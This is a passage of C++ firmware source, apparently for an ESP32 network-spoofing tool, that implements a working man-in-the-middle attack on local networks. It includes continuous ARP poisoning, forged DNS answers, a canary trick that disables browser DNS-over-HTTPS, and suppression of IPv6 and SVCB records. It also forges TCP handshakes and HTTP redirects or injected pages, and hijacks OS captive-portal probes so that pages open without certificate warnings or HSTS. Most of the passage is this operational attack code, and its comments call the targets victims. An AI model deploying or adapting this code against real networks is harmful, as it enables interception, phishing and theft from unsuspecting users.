    d[3] = (uint8_t)(0x80 | (rcode & 0x0F)); // RA + RCODE
    d[5] = 1;                               // QDCOUNT
    if (qlen) memcpy(d + 12, slot->data + 12, qlen);
    return _txUdpRaw(slot->clientMac, slot->dstIp, slot->srcIp, 53, slot->srcPort, d, 12 + qlen);
}

static void _handleDns(NetSpoofSlot *slot) {
    if (!slot || !s_l4b || !s_l4) return;
    uint16_t txid = 0, qtype = 0, qclass = 0;
    char name[80];
    if (!_dnsQuestion(slot->data, slot->copyLen, &txid, name, sizeof(name), &qtype, &qclass)) return;

    s_dnsQueries++;
    String qname(name);

    // Firefox asks for this canary to decide whether DNS-over-HTTPS is safe to
    // use; NXDOMAIN is the documented "no DoH here" answer. Without it a
    // DoH-first browser resolves everything itself and never sees a rule.
    if (qtype == 1 && qname.equalsIgnoreCase("use-application-dns.net")) {
        size_t qEnd = _dnsQuestionEnd(slot->data, slot->copyLen);
        if (qEnd && _sendDnsStatus(slot, qEnd, txid, 3)) s_dnsAnswers++;
        _capturePush(slot, "DNS", name, "canary: no DoH", 1);
        return;
    }

    // Only the hosts a redirect actually points at resolve for real; they are
    // registered as pass-through when the rule is added. Everything else stays
    // pinned to the board for the whole run: the old per-client "already served"
    // grace period switched that client's next lookups back to the real
    // resolver, so the first page worked and every site visited after it
    // bypassed the engine entirely.
    bool passthrough = s_passCount > 0 && _dnsPassMatch(qname);
    if (qtype == 1 && passthrough) {
        IPAddress real;
        if (_resolveUpstream(qname, real)) {
            size_t payloadLen =
                wifi_build_dns_response(s_l4b, NETSPOOF_FRAME_MAX, txid, name, real.toString().c_str(), 60);
            if (payloadLen &&
                _txUdpRaw(slot->clientMac, slot->dstIp, slot->srcIp, 53, slot->srcPort, s_l4b, payloadLen)) {
                s_dnsAnswers++;
                _capturePush(slot, "DNS", name, real.toString().c_str(), 1);
                return;
            }
        }
        // A failed real lookup falls through to the pin, so the client still
        // reaches the engine instead of getting nothing.
    }

    // Force the IPv4/TCP path while intercepting: no AAAA, no SVCB/HTTPS RR.
    // AAAA/SVCB/HTTPS are suppressed whenever a guard is armed - including a
    // DNS-only payload. A real AAAA sends the client over IPv6, which this engine
    // cannot poison, and a real HTTPS RR hands it the h3 endpoint, which it
    // cannot terminate. Both are exactly the bypass this release is about.
    if ((qtype == 28 || qtype == 64 || qtype == 65) && _mitmFallbackGuard()) {
        size_t qEnd = _dnsQuestionEnd(slot->data, slot->copyLen);
        if (qEnd && _sendEmptyDns(slot, qEnd)) s_dnsAnswers++;
        s_svcbSuppressed++;
        _capturePush(slot, "DNS", name, qtype == 28 ? "no AAAA" : "no SVCB", 1);
        return;
    }

    IPAddress answer;
    bool haveAnswer = false;

    // While the HTTPS endpoint is running, every A query must land on this
    // board or the victim's TLS connection never reaches the local server.
    // This deliberately takes precedence over the user's DNS rules: a specific
    // rule (e.g. "example.com 1.2.3.4") would otherwise send HTTPS to a host
    // that cannot present a certificate for the name.
    if (s_httpsActive && qtype == 1 && WiFi.isConnected()) {
        answer = WiFi.localIP();
        haveAnswer = (uint32_t)answer != 0;
    }
    if (!haveAnswer) haveAnswer = netspoof_dns_lookup(qname, answer);
    if (!haveAnswer) {
        _capturePush(slot, "DNS", name, "", 0);
        return;
    }
    if (qtype != 1) { // only A records are answered; AAAA etc. are left alone
        _capturePush(slot, "DNS", name, "", 0);
        return;
    }

    // A pinned answer must not outlive the run. The TTL is `mitm.dns_ttl`
    // (seconds, default 5): long enough to cover one page load, short enough
    // that the real resolver takes over when the engine stops. A stop forces 0
    // for anything still queued, so the last answer cannot be cached at all.
    size_t payloadLen = wifi_build_dns_response(
        s_l4b, NETSPOOF_FRAME_MAX, txid, name, answer.toString().c_str(), _dnsPinnedTtl()
    );
    if (payloadLen == 0) return;

    if (_txUdpRaw(slot->clientMac, slot->dstIp, slot->srcIp, 53, slot->srcPort, s_l4b, payloadLen)) {
        s_dnsAnswers++;
        _capturePush(slot, "DNS", name, answer.toString().c_str(), 1);
    } else {
        _capturePush(slot, "DNS", name, "", 0);
    }
}

 // -- HTTP rules -----------------------------------------------------------

static bool _httpRuleMatch(const NetSpoofRule &r, const String &host, const String &url) {
    if (r.wildcard) return true;
    if (r.match.length() == 0) return false;
    if (host.equalsIgnoreCase(r.match)) return true;
    if (host.indexOf(r.match) >= 0) return true;
    if (url.indexOf(r.match) >= 0) return true;
    if (r.match.startsWith("*.")) {
        String bare = r.match.substring(2);
        if (host.equalsIgnoreCase(bare)) return true;
        String suffix = "." + bare;
        if (host.length() > suffix.length() &&
            host.substring(host.length() - suffix.length()).equalsIgnoreCase(suffix)) {
            return true;
        }
    }
    return false;
}

/// Parse the request line and Host header out of an HTTP request.
static void _parseHttp(
    const uint8_t *data, size_t len, String &method, String &path, String &host
) {
    String head;
    head.reserve(len + 1);
    for (size_t i = 0; i < len; i++) {
        char c = (char)data[i];
        if (c == '\0') break;
        head += c;
    }

    int sp1 = head.indexOf(' ');
    if (sp1 > 0) {
        method = head.substring(0, sp1);
    } else {
        method = "GET";
        sp1 = -1;
    }
    if (sp1 >= 0) {
        int sp2 = head.indexOf(' ', sp1 + 1);
        path = (sp2 > sp1) ? head.substring(sp1 + 1, sp2) : head.substring(sp1 + 1);
    } else {
        path = "/";
    }
    path.trim();

    // Host header, case-insensitive search over the header block.
    String lower = head;
    lower.toLowerCase();
    int h = lower.indexOf("\nhost:");
    if (h >= 0) {
        int start = h + 6;
        int end = lower.indexOf('\r', start);
        if (end < 0) end = lower.indexOf('\n', start);
        if (end < 0) end = head.length();
        host = head.substring(start, end);
        host.trim();
    }
    host.toLowerCase();
    method.toUpperCase();
    if (method.length() > 7) method = method.substring(0, 7);
    if (path.length() > 95) path = path.substring(0, 95);
    if (host.length() > 47) host = host.substring(0, 47);
}

 /// Build "HTTP/1.1 302 Found..." style responses into @p out.
static size_t _buildHttpResponse(
    char *out, size_t cap, int status, const char *reason, const char *contentType, const String &body,
    const String &location
) {
    String head;
    head.reserve(256);
    head += "HTTP/1.1 ";
    head += String(status);
    head += " ";
    head += reason;
    head += "\r\n";
    if (location.length()) {
        head += "Location: ";
        head += location;
        head += "\r\n";
    }
    if (contentType && *contentType) {
        head += "Content-Type: ";
        head += contentType;
        head += "\r\n";
    }
    head += "Connection: close\r\n";
    head += "Cache-Control: no-store\r\n";

    // Content-Length must match what actually goes on the wire, so work out how
    // much of the body fits before fixing the header up.
    size_t room = cap > head.length() + 32 ? cap - head.length() - 32 : 0;
    size_t bodyLen = body.length();
    if (bodyLen > room) bodyLen = room;

    head += "Content-Length: ";
    head += String((unsigned)bodyLen);
    head += "\r\n\r\n";

    size_t total = head.length() + bodyLen;
    if (total > cap) return 0;
    memcpy(out, head.c_str(), head.length());
    if (bodyLen) memcpy(out + head.length(), body.c_str(), bodyLen);
    return total;
}

///
/// Answer the client's SYN with a forged SYN-ACK.
///
/// Without this the engine can never see a request: the destination is a host
/// on the internet (or the gateway), so its own stack is the only thing that
/// would answer the handshake - and the L2 hook swallows the SYN instead of
/// forwarding it (the ESP cannot route). The GET only exists after a handshake
/// succeeded, so the board has to complete that handshake itself. Answering the
/// SYN is enough: the client's next segment carries `ack = our ISN + 1`, and
/// `_handleHttp()` already uses the client's ack as the sequence of its forged
/// response, so no connection table is needed here.
static void _handleSyn(NetSpoofSlot *slot) {
    static uint32_t s_isn = 0;
    if (!(slot->flags & 0x02)) return; // SYN
    if (!s_isn) s_isn = esp_random() | 1;
    s_isn += 0x00010000; // a new initial sequence number per connection
    _txTcpRaw(
        slot->clientMac, slot->dstIp, slot->srcIp, slot->dstPort, slot->srcPort, s_isn, slot->seq + 1, 0x12,
        NULL, 0
    );
}

/// The rule selected for one web request (shared by HTTP and HTTPS).
struct NetSpoofWebDecision {
    int redirect = -1;
    int inject = -1;
    String location;
    String html;
};

/**
 * @brief Pick the redirect/injection rule for a request.
 *
 * Redirects win over injections, exactly as the plaintext path always did.
 * @p url carries the scheme (http:// or https://) as well as the host and path,
 * and the Host header is matched on its own too.
 */
static void _webDecide(const String &host, const String &url, NetSpoofWebDecision &d, bool wantBody = true) {
    _ensure_mutex();
    _lock();
    for (int i = 0; i < s_redirCount && d.redirect < 0; i++) {
        if (_httpRuleMatch(s_redirRules[i], host, url)) d.redirect = i;
    }
    for (int i = 0; i < s_injectCount && d.inject < 0; i++) {
        if (_httpRuleMatch(s_injectRules[i], host, url)) d.inject = i;
    }
    if (d.redirect >= 0) {
        d.location = s_redirRules[d.redirect].value;
        s_redirRules[d.redirect].hits++;
    } else if (d.inject >= 0) {
        // The HTTPS path streams the page straight from the rule (PSRAM copy +
        // 512 B chunks), so it must not also copy the whole body into a String
        // here: that copy is what made every TLS session allocate and free a
        // multi-KB internal block. The plaintext path needs the copy because it
        // builds the response in one frame.
        if (wantBody) d.html = s_injectRules[d.inject].value;
        s_injectRules[d.inject].hits++;
    }
    _unlock();
}

///
/// Is this request one of the OS "is the network captive?" probes?
///
/// This is the only HTTP a modern phone still sends in the clear while its user
/// browses, and it is what decides whether the phone offers its own sign-in
/// browser. Answering a probe with anything other than 204 tells the OS the
/// network is captive, and the OS then opens that answer in a browser sheet of
/// its own - no certificate warning, no typed URL, no HSTS. That is the one
/// route a redirect has to a modern client, so the probes are recognised by
/// name and answered deliberately instead of being left to a wildcard rule.
static bool _portalProbe(const String &host, const String &path) {
    static const char *probeHosts[] = {
        "connectivitycheck.gstatic.com", "connectivitycheck.android.com", "clients3.google.com",
        "connect.rom.miui.com",         "captive.apple.com",         "captive.g.aaplimg.com",
        "detectportal.firefox.com",     "msftconnecttest.com",       "www.msftconnecttest.com",
        "ipv6.msftconnecttest.com",     "nmcheck.gnome.org",         "network-test.debian.org",
        "www.msftncsi.com",             "dns.msftncsi.com",
    };
    static const char *probePaths[] = {
        "/generate_204", "/gen_204", "/hotspot-detect.html", "/connecttest.txt",
        "/ncsi.txt",      "/success.txt", "/canonical.html",      "/library/test/success.html",
        "/mobile/status.php", "/redirect",
    };
    for (size_t i = 0; i < sizeof(probeHosts) / sizeof(probeHosts[0]); i++) {
        if (host.equalsIgnoreCase(probeHosts[i])) return true;
    }
    for (size_t i = 0; i < sizeof(probePaths) / sizeof(probePaths[0]); i++) {
        if (path.indexOf(probePaths[i]) == 0) return true;
    }
    return false;
}

/// Handle one queued HTTP request: match a rule and answer it.
static void _handleHttp(NetSpoofSlot *slot) {
    if (!slot || !s_l4b) return;
    s_httpRequests++;

    String method, path, host;
    _parseHttp(slot->data, slot->copyLen, method, path, host);
    String url = "http://" + host + path;

    NetSpoofWebDecision d;
    _webDecide(host, url, d);

    if (d.redirect < 0 && d.inject < 0) {
        _capturePush(slot, method.c_str(), host.c_str(), path.c_str(), 0);
        return;
    }

    // A captive-portal probe while any rule is armed. With a `portal` page this
    // answers 200 + that HTML, so the OS sign-in sheet renders it directly; a
    // plain redirect payload answers 302 to its own target. Either way the page
    // appears without the user's browser or its certificate rules being involved.
    bool probe = (d.inject >= 0 || d.redirect >= 0) && _portalProbe(host, path);

    // The response must fit one ethernet frame: 1514 - 14 eth - 20 ip - 20 tcp.
    const size_t kMaxPayload = 1450;
    size_t payloadLen;
    uint8_t action = 0;
    if (probe) {
        String body = netspoof_http_portal_page();
        if (body.length()) {
            payloadLen = _buildHttpResponse(
                (char *)s_l4b, kMaxPayload, 200, "OK", "text/html; charset=utf-8", body, String()
            );
            action = 2;
        } else {
            String loc = d.redirect >= 0 ? d.location : ("http://" + WiFi.localIP().toString() + "/");
            payloadLen = _buildHttpResponse(
                (char *)s_l4b, kMaxPayload, 302, "Found", "text/html; charset=utf-8", String(), loc
            );
            action = 1;
        }
        if (payloadLen) {
            Serial.printf("[NETSPOOF] captive probe %s%s\n", host.c_str(), path.c_str());
        }
    } else if (d.redirect >= 0) {
        // A long Location is trimmed: an over-long redirect is worse than a
        // slightly different one, because an oversized frame never leaves.
        while (d.location.length() > 900) d.location = d.location.substring(0, d.location.length() - 1);
        payloadLen = _buildHttpResponse(
            (char *)s_l4b, kMaxPayload, 302, "Found", NULL, String(), d.location
        );
        action = 1;
    } else {
        payloadLen = _buildHttpResponse(
            (char *)s_l4b, kMaxPayload, 200, "OK", "text/html; charset=utf-8", d.html, String()
        );
        action = 2;
    }
    if (payloadLen == 0) {
        _capturePush(slot, method.c_str(), host.c_str(), path.c_str(), 0);
        return;
    }

    // The client's ACK is the sequence number it expects next from the server,
    // and our segment has to acknowledge everything the client sent.
    uint32_t ack = slot->seq + slot->payloadLen;
    if (slot->flags & 0x02) ack++; // SYN
    if (slot->flags & 0x01) ack++; // FIN

    bool sent = _txTcpRaw(
        slot->clientMac, slot->dstIp, slot->srcIp, slot->dstPort, slot->srcPort, slot->ack, ack, 0x18,
        s_l4b, payloadLen
    );
    if (sent) {
        // The response says Connection: close, so close too. Without the FIN the
        // client keeps a half-open socket until its own timeout (curl and the
        // raw test client both waited the full 5-8 s for an EOF that never came).
        _txTcpRaw(
            slot->clientMac, slot->dstIp, slot->srcIp, slot->dstPort, slot->srcPort,
            slot->ack + payloadLen, ack, 0x11, NULL, 0
        );
        if (action == 1) s_httpRedirected++;
        else s_httpInjected++;
    }
    _capturePush(slot, method.c_str(), host.c_str(), path.c_str(), sent ? action : 0);
}

/**
 * @brief Extract the SNI host name from a TLS ClientHello.
 *
 * Only the first record is inspected; a ClientHello normally fits in one and
 * the hook copies 640 bytes. Every length is bounds-checked, so a malformed or
 * truncated hello simply yields an empty name instead of reading past the
 * captured bytes.
 */
static bool _tlsSni(const uint8_t *d, size_t len, char *out, size_t cap) {
    if (out == nullptr || cap == 0) return false;
    out[0] = '\0';
    if (len < 9 || d[0] != 0x16 || d[1] != 0x03) return false; // TLS handshake

    size_t recordLen = ((size_t)d[3] << 8) | d[4];
    size_t end = 5 + recordLen;
    if (recordLen == 0 || end > len) end = len; // truncated copy: parse what we have

    const uint8_t *hs = d + 5;
    size_t hsLen = end - 5;
    if (hsLen < 4 || hs[0] != 0x01) return false; // ClientHello
    size_t helloLen = ((size_t)hs[1] << 16) | ((size_t)hs[2] << 8) | hs[3];
    if (helloLen + 4 < hsLen) hsLen = helloLen + 4;

    size_t p = 4;
    if (p + 34 > hsLen) return false; // version + random
    p += 34;
    if (p + 1 > hsLen) return false;
    size_t sid = hs[p++];
    if (p + sid > hsLen) return false;
    p += sid;
    if (p + 2 > hsLen) return false;
    size_t cs = ((size_t)hs[p] << 8) | hs[p + 1];
    p += 2;
    if (p + cs > hsLen) return false;
    p += cs;
    if (p + 1 > hsLen) return false;
    size_t cm = hs[p++];
    if (p + cm > hsLen) return false;
    p += cm;
    if (p + 2 > hsLen) return false;
    size_t extLen = ((size_t)hs[p] << 8) | hs[p + 1];
    p += 2;
    size_t extEnd = p + extLen;
    if (extEnd > hsLen) extEnd = hsLen;

    while (p + 4 <= extEnd) {
        uint16_t type = ((uint16_t)hs[p] << 8) | hs[p + 1];
        size_t elen = ((size_t)hs[p + 2] << 8) | hs[p + 3];
        p += 4;
        if (p + elen > extEnd) break;
        if (type == 0 && elen >= 5) { // server_name
            const uint8_t *e = hs + p;
            size_t listLen = ((size_t)e[0] << 8) | e[1];
            size_t listEnd = 2 + listLen;
            if (listEnd > elen) listEnd = elen;
            size_t q = 2;
            while (q + 3 <= listEnd) {
                uint8_t nameType = e[q];
                size_t nlen = ((size_t)e[q + 1] << 8) | e[q + 2];
                q += 3;
                if (q + nlen > listEnd) break;
                if (nameType == 0 && nlen > 0) {
                    size_t n = nlen < cap - 1 ? nlen : cap - 1;
                    for (size_t i = 0; i < n; i++) {
                        char c = (char)e[q + i];
                        if (c >= 'A' && c <= 'Z') c = (char)(c - 'A' + 'a');
                        out[i] = c;
                    }
                    out[n] = '\0';
                    return n > 0;
                }
                q += nlen;
            }
        }
        p += elen;
    }
    return false;
}

/**
 * @brief A TLS connection to a remote address: record its SNI, then reset it.
 *
 * This is the cached-IP / secure-DNS case: the client never asked us for the
 * address, so it is not talking to this board's TLS endpoint and a redirect
 * cannot be forged. Logging the host and failing the connection is the honest
 * result; when the DNS answer did point here the connection is delivered to the
 * secure server instead and never reaches this function.
 */
static void _handleTls(NetSpoofSlot *slot) {
    char sni[80] = {0};
    bool have = _tlsSni(slot->data, slot->copyLen, sni, sizeof(sni));
    String m = _macStr(slot->clientMac);
    _capturePushEx(
        NETSPOOF_CAPTURE_HTTPS, slot->srcIp, m.c_str(), "TLS", have ? sni : "", "",
        have ? "ClientHello" : "ClientHello (no SNI)", 0
    );
    uint32_t ack = slot->seq + slot->payloadLen;
    _txTcpRaw(
        slot->clientMac, slot->dstIp, slot->srcIp, slot->dstPort, slot->srcPort, slot->ack, ack, 0x14,
        NULL, 0
    );
}

/**
 * @brief Record what one frame says, without answering it.
 *
 * The recon path (a payload with no page/redirect/DNS rule, only `forward` and
 * `info`/`probe`) has to show which domains a network visits without changing a
 * single packet. With no rule armed the engines answer nothing, so they would
 * record nothing either; this walks the same headers they do and pushes a
 * capture for the DNS question name, the plaintext HTTP Host header and the TLS
 * SNI - together, "the domains this network is talking to". Action 0 means
 * observed only, so the run feed prints it as a plain visit.
 */
static void _observeFrame(
    const uint8_t *frame, uint16_t total, uint8_t ihl, uint8_t proto, uint32_t srcIp, uint32_t dstIp
) {
    if (total < (uint16_t)(14 + ihl)) return;
    const uint8_t *l4 = frame + 14 + ihl;
    uint16_t avail = (uint16_t)(total - 14 - ihl);
    if (avail < 8) return;
    uint16_t srcPort = ((uint16_t)l4[0] << 8) | l4[1];
    uint16_t dstPort = ((uint16_t)l4[2] << 8) | l4[3];
    String mac = _macStr(frame + 6);

    if (proto == 17) {
        if (dstPort != 53) return;
        uint16_t udpLen = ((uint16_t)l4[4] << 8) | l4[5];
        if (udpLen < 8 || udpLen > avail) return;
        uint16_t txid = 0, qtype = 0, qclass = 0;
        char name[80];
        if (!_dnsQuestion(l4 + 8, (size_t)(udpLen - 8), &txid, name, sizeof(name), &qtype, &qclass)) return;
        s_dnsQueries++;
        _capturePushEx(NETSPOOF_CAPTURE_DNS, srcIp, mac.c_str(), "DNS", name, "", "", 0);
        return;
    }

    if (proto != 6 || avail < 20) return;
    uint8_t dataOff = (uint8_t)((l4[12] >> 4) * 4);
    if (dataOff < 20 || (uint16_t)(dataOff + 1) > avail) return;
    uint16_t ipTotal = ((uint16_t)frame[16] << 8) | frame[17]; // IPv4 total length
    if (ipTotal < (uint16_t)(ihl + dataOff)) return;
    uint16_t payloadLen = (uint16_t)(ipTotal - ihl - dataOff);
    if (payloadLen == 0) return;
    uint16_t copyLen = (uint16_t)(avail - dataOff);
    if (copyLen > payloadLen) copyLen = payloadLen;
    if (copyLen > NETSPOOF_HOOK_COPY) copyLen = NETSPOOF_HOOK_COPY;
    if (copyLen == 0) return;
    const uint8_t *payload = l4 + dataOff;

    if (copyLen >= 3 && payload[0] == 0x16 && payload[1] == 0x03) {
        char sni[80] = {0};
        bool have = _tlsSni(payload, copyLen, sni, sizeof(sni));
        _capturePushEx(
            NETSPOOF_CAPTURE_HTTPS, srcIp, mac.c_str(), "TLS", have ? sni : "", "",
            have ? "ClientHello" : "ClientHello (no SNI)", 0
        );
        return;
    }
    if (_looksHttp((const char *)payload, copyLen)) {
        String method, path, host;
        _parseHttp(payload, copyLen, method, path, host);
        if (dstPort != 80) path = ":" + String(dstPort) + path;
        _capturePushEx(
            NETSPOOF_CAPTURE_HTTP, srcIp, mac.c_str(), method.c_str(), host.c_str(), path.c_str(), "", 0
        );
    }
}

/// A non-HTTP TCP flow: reset it so the client fails fast instead of hanging.
static void _handleOtherTcp(NetSpoofSlot *slot) {
    uint32_t ack = slot->seq + slot->payloadLen;
    _txTcpRaw(
        slot->clientMac, slot->dstIp, slot->srcIp, slot->dstPort, slot->srcPort, slot->ack, ack, 0x14,
        NULL, 0
    );
}

// ===========================================================================
// 7. Service task
// ===========================================================================

static void _svcLoop(void *arg) {
    (void)arg;
    uint32_t lastPoison = 0;
    int macProbeIdx = 0;

    while (s_svcRun) {
        NetSpoofSlot *slot = _slotTake();
        if (slot) {
            if (slot->kind == 0) {
                if (s_dnsActive) _handleDns(slot);
            } else if (slot->kind == 2) {
                if (s_httpActive || s_httpsActive) _handleSyn(slot);
            } else if (slot->kind == 3) {
                if (s_httpActive || s_httpsActive) _handleTls(slot);
            } else if (slot->kind == 4) {
                if (s_httpActive || s_httpsActive) _handleOtherTcp(slot);
            } else {
                if (s_httpActive) _handleHttp(slot);
            }
            _slotRelease(slot);
        }

        uint32_t now = millis();
        int livePairs = _pairCountNow();
        // Re-poison period scales with the pair count. Two ARP frames per pair
        // every 250 ms is 1600 frames/s of airtime at 200 pairs, which starves
        // the very traffic it is supposed to carry; one pass per ~1.8 s still
        // refreshes every cache well inside the 20 s ARP entry timeout.
        uint32_t poisonPeriod = NETSPOOF_POISON_INTERVAL_MS + (uint32_t)livePairs * 8;
        if (now - lastPoison >= poisonPeriod) {
            lastPoison = now;
            for (int i = 0; i < livePairs; i++) {
                NetSpoofPair p;
                if (_pairCopy(i, &p)) _poisonPair(p, 1);
            }
            // A phone that enables a randomised MAC changes its L2 address
            // after joining while keeping its IPv4 address, so a pair pinned to
            // the old MAC silently stops reaching it. Probe one pair per cycle
            // (round-robin, cheap) and adopt a changed target MAC when the
            // board's own neighbour table learns it; the next poison pass then
            // covers the new address instead of the stale one.
            if (livePairs > 0) {
                NetSpoofPair p;
                int idx = macProbeIdx++ % livePairs;
                if (_pairCopy(idx, &p)) {
                    uint8_t fresh[6] = {0};
                    bool changed = _arpTableLookup(p.target, fresh) &&
                                   !_sameMac(fresh, p.targetMac) && !_sameMac(fresh, s_myMac) &&
                                   !_sameMac(fresh, p.gatewayMac);
                    if (changed) {
                        _lock();
                        if (idx < s_pairCount && s_pairs()[idx].target == p.target) {
                            memcpy(s_pairs()[idx].targetMac, fresh, 6);
                        }
                        _unlock();
                        Serial.printf(
                            "[NETSPOOF] target %s moved to %s (randomised MAC)\n",
                            p.target.toString().c_str(),
                            _macStr(fresh).c_str()
                        );
                    } else {
                        struct netif *iface = _staNetif();
                        if (iface) {
                            ip4_addr_t ti = {_ip32(p.target)};
                            LOCK_TCPIP_CORE();
                            etharp_request(iface, &ti);
                            UNLOCK_TCPIP_CORE();
                        }
                    }
                }
            }
        }

        // Keep IPv6 retired for the poisoned clients: a modern device with a
        // working IPv6 default route resolves and streams over it, and none of
        // that traffic ever reaches the IPv4 poison. The RA is unicast to each
        // victim, so no other host on the network is affected. It runs whenever
        // something is being intercepted, not only while forwarding: a
        // DNS-only attack (or a payload whose `forward auto` failed) is exactly
        // the case where the victim's IPv6 resolver would keep answering every
        // name for real, and the RA also carries the RDNSS lifetime 0 that makes
        // Android fall back to its IPv4 resolver - without that, `https://`
        // names never reached this engine at all.
        if (s_forwardActive || s_dnsActive || s_httpsActive) {
            static uint32_t lastRa = 0;
            if (now - lastRa >= (uint32_t)(1500 + livePairs * 10)) {
                lastRa = now;
                for (int i = 0; i < livePairs; i++) {
                    NetSpoofPair p;
                    if (_pairCopy(i, &p)) _sendRaRetire(p.targetMac, p.gatewayMac);
                }
            }
        }

        // Claim the router's IPv6 address for every poisoned client, so their
        // IPv6 traffic - a DNS query to the RDNSS resolver above all - arrives
        // here instead of going straight to the router. One extra unicast frame
        // per pair at the RA cadence; nothing is broadcast.
        if (s_forwardActive || s_dnsActive || s_httpsActive) {
            static uint32_t lastNa = 0;
            if (now - lastNa >= (uint32_t)(1200 + livePairs * 10)) {
                lastNa = now;
                for (int i = 0; i < livePairs; i++) {
                    NetSpoofPair p;
                    if (_pairCopy(i, &p)) _sendNaClaim(p.targetMac, p.gatewayMac);
                }
            }
        }

        vTaskDelay(pdMS_TO_TICKS(NETSPOOF_SVC_TICK_MS));
    }

    s_svcTask = NULL;
    vTaskDelete(NULL);
}

static void _svcStart() {
    if (s_svcTask) return;
    _buffersEnsure();
    s_svcRun = true;
    if (xTaskCreateUniversal(
            _svcLoop, "netspoofSvc", 4096, NULL, 1, &s_svcTask, ARDUINO_RUNNING_CORE
        ) != pdPASS) {
        s_svcTask = NULL;
        s_svcRun = false;
        Serial.println("[NETSPOOF] could not start the service task");
    }
}

static void _svcStopIfIdle() {
    if (s_svcTask && !netspoof_arp_active() && !s_dnsActive && !s_httpActive && !s_httpsActive && !s_observe) {
        s_svcRun = false;
    }
}

 // -- Observe-only recon ---------------------------------------------------

bool netspoof_observe_active() { return s_observe; }

bool netspoof_observe_start(String &err) {
    if (!netspoof_wifi_ready(err)) return false;
    _svcStart();
    _hookInstall();
    s_observe = true;
    err = "";
    return true;
}

void netspoof_observe_stop() {
    s_observe = false;
    // Forwarding owns the hook while it is up (it bridges through it), so only
    // drop it when nothing else needs it.
    if (!s_dnsActive && !s_httpActive && !s_httpsActive && !s_forwardActive) _hookUninstall();
    _svcStopIfIdle();
}

// ===========================================================================
// 8. DNS / HTTP public API
// ===========================================================================

bool netspoof_dns_active() { return s_dnsActive; }
uint32_t netspoof_dns_queries() { return s_dnsQueries; }
uint32_t netspoof_dns_answers() { return s_dnsAnswers; }

// Transport-fallback counters (1.4). See _mitmFallbackGuard().
uint32_t netspoof_quic_dropped() { return s_quicDropped; }
uint32_t netspoof_dot_dropped() { return s_dotDropped; }
uint32_t netspoof_svcb_suppressed() { return s_svcbSuppressed; }
uint32_t netspoof_ipv6_dropped() { return s_ipv6Dropped; }

/// 1.6 item 1: IPv6 DNS queries seen (answered or not).
uint32_t netspoof_ipv6_dns() { return s_ipv6Dns; }

/// 1.6 item 1: IPv6 DNS queries that were answered over IPv6.
uint32_t netspoof_ipv6_answers() { return s_ipv6Answers; }

/// 1.6: Neighbor Advertisements sent to claim the router's IPv6 address.
uint32_t netspoof_ipv6_na() { return s_ipv6NaSent; }

/// 1.6: distinct next-hop addresses learned for the claim (0 = EUI-64 fallback).
uint32_t netspoof_ipv6_claims() { return (uint32_t)s_claimCount; }

bool netspoof_dns_add_rule(const String &domain, const String &ip, bool wildcard, String &err) {
    IPAddress parsed;
    String value = ip;
    value.trim();
    bool token = _dnsValueIsToken(value);
    if (!token && !parsed.fromString(value.c_str())) {
        err = "invalid IPv4 address: " + ip;
        return false;
    }
    if (token) value.toLowerCase();
    if (wildcard && domain.length() == 0) {
        // ok: startAll('*', ip)
    } else if (domain.length() == 0) {
        err = "domain is required";
        return false;
    }

    _ensure_mutex();
    _lock();
    if (s_dnsRuleCount >= NETSPOOF_MAX_RULES) {
        _unlock();
        err = "too many DNS rules (max " + String(NETSPOOF_MAX_RULES) + "); clearRules() first";
        return false;
    }
    // Replace an existing rule for the same pattern.
    for (int i = 0; i < s_dnsRuleCount; i++) {
        if (s_dnsRules[i].match.equalsIgnoreCase(domain)) {
            s_dnsRules[i].value = token ? value : parsed.toString();
            s_dnsRules[i].wildcard = wildcard;
            _unlock();
            return true;
        }
    }
    NetSpoofRule &r = s_dnsRules[s_dnsRuleCount++];
    r.match = domain;
    r.match.toLowerCase();
    r.value = token ? value : parsed.toString();
    r.wildcard = wildcard;
    r.hits = 0;
    _unlock();
    return true;
}

void netspoof_dns_clear_rules() {
    _ensure_mutex();
    _lock();
    s_dnsRuleCount = 0;
    _unlock();
}

int netspoof_dns_rule_count() {
    _lock();
    int n = s_dnsRuleCount;
    _unlock();
    return n;
}

const NetSpoofRule *netspoof_dns_rule(int idx) {
    if (idx < 0 || idx >= s_dnsRuleCount) return NULL;
    return &s_dnsRules[idx];
}

bool netspoof_dns_start(String &err) {
    if (!netspoof_wifi_ready(err)) return false;
    _ensure_mutex();
    if (netspoof_dns_rule_count() == 0) {
        err = "no DNS rules; call dnsSpoof.start(domain, ip) or dnsSpoof.startAll('*', ip) first";
        return false;
    }
    _svcStart();
    _hookInstall();
    s_dnsTtlZero = false;
    s_dnsActive = true;
    err = "";
    return true;
}

bool netspoof_dns_stop(String &err) {
    (void)err;
    // The HTTPS endpoint answers every A record with this board's address, so
    // it owns an active DNS responder for as long as it runs. Stopping DNS
    // underneath it would silently break every HTTPS redirect; HTTPS stop
    // releases the responder when it no longer needs it.
    if (s_httpsActive) return true;
    s_dnsTtlZero = true; // anything still queued answers with TTL 0
    s_dnsActive = false;
    if (!s_httpActive) _hookUninstall();
    _svcStopIfIdle();
    return true;
}

bool netspoof_http_active() { return s_httpActive; }
uint32_t netspoof_http_requests() { return s_httpRequests; }
uint32_t netspoof_http_redirected() { return s_httpRedirected; }
uint32_t netspoof_http_injected() { return s_httpInjected; }

static bool _httpAddRule(NetSpoofRule *list, int &count, const String &pattern, const String &value, bool wildcard, String &err) {
    if (!wildcard && pattern.length() == 0) {
        err = "pattern is required (use '*' or pass wildcard)";
        return false;
    }
    if (value.length() == 0) {
        err = "value is required";
        return false;
    }
    _ensure_mutex();
    _lock();
    if (count >= NETSPOOF_MAX_RULES) {
        _unlock();
        err = "too many rules (max " + String(NETSPOOF_MAX_RULES) + "); clearRules() first";
        return false;
    }
    for (int i = 0; i < count; i++) {
        if (list[i].match.equalsIgnoreCase(pattern)) {
            list[i].value = value;
            list[i].wildcard = wildcard;
            _unlock();
            return true;
        }
    }
    NetSpoofRule &r = list[count++];
    r.match = pattern;
    r.match.toLowerCase();
    r.value = value;
    r.wildcard = wildcard;
    r.hits = 0;
    _unlock();
    return true;
}

/// Host part of a URL ("https://www.youtube.com:443/watch?x=1" ->
/// "www.youtube.com").
static String _urlHost(const String &url) {
    int p = url.indexOf("://");
    int start = (p >= 0) ? p + 3 : 0;
    int end = url.length();
    for (int i = start; i < (int)url.length(); i++) {
        char c = url[i];
        if (c == '/' || c == ':' || c == '?' || c == '#') {
            end = i;
            break;
        }
    }
    String h = url.substring(start, end);
    h.trim();
    h.toLowerCase();
    return h;
}

void netspoof_dns_add_passthrough(const String &host) {
    String h = host;
    h.trim();
    h.toLowerCase();
    if (h.length() == 0) return;
